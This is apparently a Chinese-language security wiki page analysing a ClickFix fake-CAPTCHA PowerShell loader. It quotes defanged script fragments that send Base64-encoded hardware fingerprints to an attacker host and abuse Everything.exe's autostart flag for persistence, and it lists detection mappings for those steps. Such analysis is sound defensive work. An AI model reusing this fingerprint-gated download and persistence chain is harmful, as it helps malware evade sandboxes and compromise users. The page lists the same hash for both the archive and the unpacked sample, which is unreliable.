---
type: sample-analysis
title: "Windows 2026-10 FakeCaptcha 7 维硬件指纹门控载荷 pidor.ps1（Base64 上报 MachineGuid/卷号/BIOS/GPU 过筛沙箱 + 滥用 VoidTools Everything.exe 官方自启参数驻留实样）"
track: ClickFix命令诱导
platform: Windows
family: "FakeCaptcha-EverythingPersist-PS1"
sha256: 7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52
sample_date: "2026-10-12"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7623bd07f235e996/7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52.ps1"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52.zip"
parent_page: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] ClearFake仿Google reCAPTCHA人机校验弹窗分步图文诱开终端粘贴命令.md"
attack_surface: ["Windows-ClickFix-loader", "hardware-fingerprint-gating"]
coercion_mechanisms: ["fake-captcha-lure"]
evasion_techniques: ["seven-field-hardware-fingerprint-gating", "legitimate-tool-startup-abuse"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] ClearFake仿Google reCAPTCHA人机校验弹窗分步图文诱开终端粘贴命令.md"
deception_subtype: clickfix_clipboard_lure
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-10 FakeCaptcha 7 维硬件指纹门控载荷 pidor.ps1（Base64 上报 MachineGuid/卷号/BIOS/GPU 过筛沙箱 + 滥用 VoidTools Everything.exe 官方自启参数驻留实样）

> 归属主线：`ClickFix` | 平台：`Windows` | 家族：`FakeCaptcha-EverythingPersist-PS1` | 关联事件页：[[[事件] ClearFake仿Google reCAPTCHA人机校验弹窗分步图文诱开终端粘贴命令]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52` |
| **归档 SHA-256（MalwareBazaar）** | `7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52` |
| **原始样本名 / 格式 / 体积** | `pidor.ps1` / `ps1` / `898` bytes |
| **捕获时间 / 家族标签** | `2026-10-12` / `FakeCaptcha-EverythingPersist-PS1` |
| **本地解压样本路径（永久留存）** | [7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/7623bd07f235e996/7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52.ps1) |
| **本地原始加密归档（永久留存）** | [7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-10-12 实时捕获的极高工程水准 FakeCaptcha 载荷脚本 **`pidor.ps1`**（仅 898 字节）。该样本展示了 2026 年 ClickFix 对抗动态沙箱的两大绝招：（1）**7 维硬件指纹前置门控**——先用 WMI 与注册表采集 `MachineGuid | C:卷序列号 | 主机名 | BIOS厂商 | 机型 | 显卡名称(Win32_VideoController) | 用户名`，拼接 Base64 后作为 URL 路径直接请求 **`hxxps://wall[.]casajuanchos[.]com/d/<BASE64_FP>`**，由远端服务端据此秒筛掉虚拟显卡/沙箱主机（拒绝返回真实二阶段！）；（2）**借知名良性软件自启参数持久化**——将下载解压的载荷伪装部署至 `%LOCALAPPDATA%\Programs\VoidTools`，调用木马化或侧载版 **`Everything.exe -install-current-user-run-on-system-startup`** 与 `-startup` 完成无异常注册表写入的合法风格持久化！

### 实测字节级取证证据
- 7 维硬件指纹门控 + VoidTools 官方自启参数铁证：`$e='$g|$v|$n|$b|$m|$gpu|$w'` -> `$u='hxxps://wall[.]casajuanchos[.]com/d/'+[Convert]::ToBase64String(...)` -> `Start-Process '$d\Everything[.]exe' '-install-current-user-run-on-system-startup'`。

## 3. 端到端诱骗与执行链条

假人机校验诱骗 Win+R 执行 -> 采集 7 维硬件与 GPU 指纹编码进 URL 躲过沙箱 -> 服务端核验为真机后下发 `Everything-1.5.0.1423b.x64.zip` -> 借 Everything 自带自启参数完成持久控机/窃密。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 PowerShell 同时采集 `MachineGuid`+`Win32_VideoController`+`Win32_BIOS` 并 Base64 拼入 `Invoke-WebRequest` URL 100% 静态判黑；`HSDR` 阻断未知来源脚本落地并启动伪装 `VoidTools\Everything.exe`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`clickfix_clipboard_lure`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 含 SG：全明文 PS1 可静态解析 7 维指纹门控下载与 Everything 驻留命令链，具备 SG 研判条件。
- **落盘二进制精确校验**：`SHA-256 = 7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7623bd07f235e996/7623bd07f235e9969183d6d4b5069b4689948e3996b04b4c5d39d90cbcbf0e52.ps1)

**实证复核摘要**：898 字节明文 PS1 与 MD 描述一致：先做 7 维硬件指纹的 URL 门控下载，再滥用 VoidTools Everything 官方自启参数驻留；属 ClickFix 后续 loader，字节可完整复核。

**本地磁盘实测证据锚点**：
- 脚本将 MachineGuid、C: 卷序列号、计算机名、BIOS 厂商、机型、GPU、用户名拼为 `$e`，Base64 后拼入 hxxps://wall[.]casajuanchos[.]com/d/ 作为服务端门控参数。
- 随后下载 `Everything-1.5.0.1423b.x64.zip` 至 %LOCALAPPDATA%\Programs\VoidTools，解压后以 `-install-current-user-run-on-system-startup` 参数启动 Everything.exe 实现自启，并删除压缩包。
<!-- CLAUDE_AUDIT_END -->
